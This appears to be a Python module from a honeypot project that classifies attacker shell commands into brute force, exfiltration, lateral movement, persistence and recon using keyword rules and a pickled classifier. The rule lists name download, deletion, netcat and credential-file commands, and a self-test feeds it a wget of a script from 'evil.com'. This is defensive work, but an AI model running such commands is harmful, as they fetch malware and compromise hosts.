import os
import joblib

MODEL_PATH = os.path.expanduser("~/ai-honeypot/ml_models/command_classifier.pkl")

# Load model once at import time
try:
    pipeline = joblib.load(MODEL_PATH)
except Exception as e:
    print(f"Warning: Could not load classifier: {e}")
    pipeline = None

RULES = {
    "brute_force":      ["hydra", "medusa", "ncrack", "chpasswd", "echo root:", "echo admin:",
                         "enable", "config terminal"],
    "exfiltration":     ["wget ", "curl -O", "curl -o", "tftp ", "ftpget",
                         "chmod 777", "chmod +x", ".sh; sh", "rm -rf *",
                         "busybox wget"],
    "lateral_movement": ["ssh ", "scp ", "ping ", "nmap ", "telnet ", "ftp ",
                         "nc ", "linuxshell", "/ip cloud"],
    "persistence":      ["authorized_keys", "mkdir .ssh", "chmod -R go=",
                         "crontab", "useradd", "adduser", "systemctl enable",
                         "ssh-rsa", "history -c"],
    "recon":            ["uname -a", "uname", "whoami", "hostname", "ifconfig",
                         "ip a", "cat /proc/cpuinfo", "cat /etc/issue", "cat /etc/passwd",
                         "free -m", "ps aux", "ps -ef", "netstat", "ls -la",
                         "ls -lh", "which ls", "lscpu", "w ", "top", "uptime",
                         "df -h", "cat /proc", "find / -writable"]
}

def rule_label(cmd: str) -> str:
    c = cmd.lower()
    for cat in ["brute_force", "exfiltration", "lateral_movement", "persistence", "recon"]:
        for kw in RULES[cat]:
            if kw in c:
                return cat
    return "unknown"

def classify_command(cmd: str) -> dict:
    rule = rule_label(cmd)
    confidence = 0.0

    if pipeline:
        try:
            proba = pipeline.predict_proba([cmd])[0]
            confidence = round(float(max(proba)) * 100, 1)
        except:
            confidence = 0.0

    return {
        "command": cmd,
        "label": rule if rule != "unknown" else (pipeline.predict([cmd])[0] if pipeline else "unknown"),
        "confidence": confidence,
        "source": "rule+ml" if rule != "unknown" else "ml_only"
    }

def classify_session(commands: list) -> dict:
    results = [classify_command(cmd) for cmd in commands]
    label_counts = {}
    for r in results:
        lbl = r["label"]
        label_counts[lbl] = label_counts.get(lbl, 0) + 1
    return {
        "commands": results,
        "label_counts": label_counts,
        "total_commands": len(commands)
    }


if __name__ == "__main__":
    test = classify_session(["whoami", "uname -a", "wget http://evil.com/mal.sh", "crontab -e"])
    for r in test["commands"]:
        print(r)
    print("Label counts:", test["label_counts"])
